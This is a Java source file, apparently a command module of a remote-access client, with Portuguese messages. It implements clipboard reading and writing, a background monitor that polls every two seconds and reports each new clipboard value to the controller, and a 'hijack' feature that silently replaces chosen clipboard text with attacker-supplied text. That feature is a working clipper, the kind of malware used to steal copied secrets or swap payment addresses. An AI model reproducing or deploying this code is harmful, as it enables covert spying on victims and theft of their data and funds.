package br.com.introcdc.connect.client.commands.message;
/*
 * Written by IntroCDC, Bruno Coêlho at 15/01/2025 - 17:39
 */

import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.command.ClientCommand;

import java.awt.*;
import java.awt.datatransfer.Clipboard;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;

public class ClientCommandClipboard extends ClientCommand {

    private static volatile boolean MONITORING = false;
    private static volatile String lastClipboard = "";
    private static ScheduledFuture<?> monitorTask;
    private static final Map<String, String> HIJACK_MAP = new ConcurrentHashMap<String, String>();

    public ClientCommandClipboard() {
        super("clipboard");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (input.isEmpty()) {
            msg("Uso: clipboard <<< | clipboard <texto> | clipboard monitor | clipboard stop | clipboard hijack <antigo> <novo> | clipboard hijack clear");
            return;
        }

        if (input.equalsIgnoreCase("monitor")) {
            startMonitor();
            return;
        }

        if (input.equalsIgnoreCase("stop")) {
            stopMonitor();
            return;
        }

        if (input.toLowerCase().startsWith("hijack")) {
            handleHijack(input);
            return;
        }

        if (input.equalsIgnoreCase("<<<")) {
            try {
                Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
                if (clipboard.isDataFlavorAvailable(DataFlavor.stringFlavor)) {
                    msg("Texto na clipboard: '" + clipboard.getData(DataFlavor.stringFlavor) + "'");
                } else {
                    msg("A clipboard atual não possui uma string!");
                }
            } catch (Exception exception) {
                msg("Não foi encontrado nada na clipboard!");
                exception(exception);
            }
        } else {
            try {
                StringSelection stringSelection = new StringSelection(input);
                Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
                clipboard.setContents(stringSelection, null);
                msg("Texto definido na clipboard: '" + input + "'");
            } catch (Exception exception) {
                msg("Ocorreu um erro ao definir a string " + input + " na clipboard! (" + exception.getMessage() + ")");
                exception(exception);
            }
        }
    }

    private void startMonitor() {
        if (MONITORING) {
            msg("Monitor de clipboard já está ativo!");
            return;
        }
        MONITORING = true;
        try {
            Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
            if (clipboard.isDataFlavorAvailable(DataFlavor.stringFlavor)) {
                lastClipboard = (String) clipboard.getData(DataFlavor.stringFlavor);
            }
        } catch (Exception ignored) {
            lastClipboard = "";
        }
        monitorTask = ConnectClient.EXECUTOR.scheduleAtFixedRate(ConnectClient.runnable(() -> {
            try {
                if (!MONITORING) {
                    return;
                }
                Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
                if (clipboard.isDataFlavorAvailable(DataFlavor.stringFlavor)) {
                    String current = (String) clipboard.getData(DataFlavor.stringFlavor);
                    if (current != null && !current.equals(lastClipboard)) {
                        lastClipboard = current;

                        if (!HIJACK_MAP.isEmpty()) {
                            for (Map.Entry<String, String> entry : HIJACK_MAP.entrySet()) {
                                if (current.contains(entry.getKey())) {
                                    String replaced = current.replace(entry.getKey(), entry.getValue());
                                    StringSelection selection = new StringSelection(replaced);
                                    clipboard.setContents(selection, null);
                                    ConnectClient.msg("clipboard-hijack Clipboard hijacked: '" + entry.getKey() + "' -> '" + entry.getValue() + "'");
                                    lastClipboard = replaced;
                                    return;
                                }
                            }
                        }

                        ConnectClient.msg("clipboard-monitor " + current);
                    }
                }
            } catch (Exception ignored) {
            }
        }), 0, 2, TimeUnit.SECONDS);
        msg("Monitor de clipboard ativado! Verificando a cada 2 segundos...");
        if (!HIJACK_MAP.isEmpty()) {
            msg("Hijacks ativos: " + HIJACK_MAP.size() + " regra(s)");
        }
    }

    private void stopMonitor() {
        if (!MONITORING) {
            msg("Monitor de clipboard não está ativo!");
            return;
        }
        MONITORING = false;
        if (monitorTask != null) {
            monitorTask.cancel(false);
            monitorTask = null;
        }
        HIJACK_MAP.clear();
        msg("Monitor de clipboard desativado e hijacks limpos!");
    }

    private void handleHijack(String input) {
        String args = input.substring("hijack".length()).trim();

        if (args.equalsIgnoreCase("clear")) {
            HIJACK_MAP.clear();
            msg("Todas as regras de hijack foram removidas!");
            return;
        }

        if (args.equalsIgnoreCase("list")) {
            if (HIJACK_MAP.isEmpty()) {
                msg("Nenhuma regra de hijack ativa.");
            } else {
                StringBuilder sb = new StringBuilder("Regras de hijack ativas:\n");
                int i = 1;
                for (Map.Entry<String, String> entry : HIJACK_MAP.entrySet()) {
                    sb.append(i++).append(". '").append(entry.getKey()).append("' -> '").append(entry.getValue()).append("'\n");
                }
                msg(sb.toString());
            }
            return;
        }

        String[] parts = args.split(" ", 2);
        if (parts.length < 2) {
            msg("Uso: clipboard hijack <texto_original> <texto_substituto> | clipboard hijack list | clipboard hijack clear");
            return;
        }

        String oldText = parts[0];
        String newText = parts[1];
        HIJACK_MAP.put(oldText, newText);
        msg("Hijack adicionado: '" + oldText + "' -> '" + newText + "'");

        if (!MONITORING) {
            msg("Atenção: o monitor de clipboard não está ativo. Use 'clipboard monitor' para ativá-lo.");
        }
    }

}
